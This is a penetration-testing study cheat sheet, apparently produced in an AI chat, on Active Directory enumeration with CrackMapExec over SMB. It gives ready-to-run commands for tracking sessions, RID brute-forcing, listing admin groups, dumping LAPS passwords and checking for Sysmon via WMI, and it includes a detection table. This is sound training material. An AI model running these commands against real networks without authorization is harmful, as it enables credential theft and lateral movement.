
---

### 📋 Part 2: The Cheat Sheet


---
tags:
  - cpts
  - penetration-testing
  - "Active Directory"
  - "SMB"
  - "Enumeration"
date: "2026-09-04"
status: complete
difficulty: intermediate
---

# Advanced SMB Mapping & Enumeration

> **🎯 Objective:** Leverage valid domain credentials to comprehensively map the Active Directory environment, identify high-value targets, and extract sensitive configuration data using CrackMapExec.

---

## 📋 Overview

After gaining an initial foothold, thorough enumeration is critical. CrackMapExec provides a suite of native flags to query Active Directory and individual hosts for logged-on users, LAPS passwords, group memberships, and system configurations via WMI, all over the SMB protocol.

**Key Concepts:**
- Session & Logged-on User Tracking
- LAPS Password Extraction
- RID Brute-Forcing for User Enumeration
- WMI Query Execution (WQL)

---

## 🔍 Phase 1: User & Session Tracking

Identify where high-value users (like Domain Admins) are currently active.

```bash
# Enumerate users actively logged on to the target
crackmapexec smb <TARGET_IP> -u <user> -p '<pass>' --loggedon-users

# Filter for a specific user (supports regex for multiple)
crackmapexec smb <TARGET_IP> -u <user> -p '<pass>' --loggedon-users --loggedon-users-filter "admin|julio"

# Enumerate active network sessions (credentials cached/used)
crackmapexec smb <TARGET_IP> -u <user> -p '<pass>' --sessions
```
> [!WARNING] Privilege Requirement
> `--loggedon-users` and `--sessions` typically require **local Administrator** privileges on the target machine to execute successfully.

---

## 💥 Phase 2: Domain & Group Enumeration

Map the Active Directory structure to find privileged accounts and hidden assets.

### 1. Enumerate Computers & Users
```bash
# List all domain-joined computers (performs an LDAP query under the hood)
crackmapexec smb <TARGET_IP> -u <user> -p '<pass>' --computers

# Brute-force RIDs to build a complete list of users/groups (Default max: 4000)
crackmapexec smb <TARGET_IP> -u <user> -p '<pass>' --rid-brute 5000
```

### 2. Enumerate Groups & Members
```bash
# List all domain groups and their member counts
crackmapexec smb <TARGET_IP> -u <user> -p '<pass>' --groups

# List members of a SPECIFIC domain group (e.g., Administrators)
crackmapexec smb <TARGET_IP> -u <user> -p '<pass>' --groups Administrators

# List local groups on the target machine
crackmapexec smb <TARGET_IP> -u <user> -p '<pass>' --local-groups
```

### 3. Extract LAPS Passwords
```bash
# Dump LAPS passwords for target machines (requires LAPS read permissions)
crackmapexec smb <TARGET_IP> -u <user> -p '<pass>' --laps

# If the local admin account was renamed, specify the username
crackmapexec smb <TARGET_IP> -u <user> -p '<pass>' --laps <custom_admin_name>
```

---

## ⚔️ Phase 3: System & WMI Enumeration

Gather low-level system information and check for defensive tools.

### 1. Enumerate Disks
```bash
# List all available drive letters on the target (e.g., C:, D:)
crackmapexec smb <TARGET_IP> -u <user> -p '<pass>' --disks
```

### 2. Execute WMI Queries (WQL)
```bash
# Query default namespace (root\cimv2) - e.g., check if Sysmon is running
crackmapexec smb <TARGET_IP> -u <user> -p '<pass>' --wmi "SELECT Caption,ProcessId FROM Win32_Process WHERE Caption LIKE '%sysmon%'"

# Query a custom namespace (e.g., root\WMI for hardware/power info)
crackmapexec smb <TARGET_IP> -u <user> -p '<pass>' --wmi "SELECT * FROM MSPower_DeviceEnable" --wmi-namespace "root\WMI"
```
> [!WARNING] WMI Privilege Requirement
> Executing WMI queries almost always requires **Administrator privileges** on the target host.

---

## 🗺️ Exam Mental Model

```text
Valid Creds -> Check LAPS (--laps) -> Map Domain (--computers, --rid-brute) -> Hunt Admins (--groups Administrators, --sessions) -> Query Defenses (--wmi) -> Pivot.
```

> [!SUCCESS] Enumeration Rule of Thumb
> Always run `--laps` immediately after getting new credentials. If the user has LAPS read rights, you can instantly bypass local admin restrictions on any domain-joined machine.

---

## 🛡️ Defensive Perspective

| Attack / Activity | Detection | Mitigation |
|---|---|---|
| RID Brute-Forcing | SIEM alerts on high volumes of `SAMR` (Security Account Manager Remote) lookup requests from a single source. | Restrict anonymous SID/Name translation. Monitor for sequential RID enumeration patterns. |
| LAPS Extraction | Event ID 4662 (Object Access) showing non-standard accounts reading `ms-Mcs-AdmPwd` attributes. | Strictly limit LAPS read permissions to dedicated break-glass accounts. Alert on anomalous reads. |
| WMI Reconnaissance | Sysmon Event ID 10 (ProcessAccess) or WMI-Activity logs showing remote WMI queries from non-admin sources. | Disable remote WMI for standard users. Monitor for WMI queries targeting `Win32_Process` or `Win32_Service`. |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. `--loggedon-users` and `--sessions` are invaluable for finding Domain Admins, but require local admin rights.
> 2. `--laps` is a high-yield command; if it works, you instantly own the local admin of those machines.
> 3. `--rid-brute` is a fast, lightweight alternative to BloodHound for building user lists (default limit: 4000).
> 4. To see *who* is in a group, append the group name: `--groups Administrators`.
> 5. WMI queries default to `root\cimv2`. Use `--wmi-namespace` to change this, but remember WMI requires admin rights.

---

## 🔗 Related Topics

- [[Active Directory: LAPS (Local Administrator Password Solution)]]
- [[Post-Exploitation: BloodHound Enumeration]]
- [[Windows: WMI (Windows Management Instrumentation) Attacks]]
- [[Impacket: lookupsid.py (RID Cycling)]]

---

## 🧪 Practice

- [ ] Use `--rid-brute` to generate a list of all users in a target domain.
- [ ] Query the `Administrators` group to identify all domain admin accounts.
- [ ] Attempt to extract LAPS passwords using `--laps`.
- [ ] Use `--wmi` to query `Win32_OperatingSystem` and retrieve the target's OS version and uptime.
```

Let me know if you are ready to move on to the **LDAP and RDP Enumeration** section, or if you want to dive deeper into how WMI queries can be used for stealthy command execution!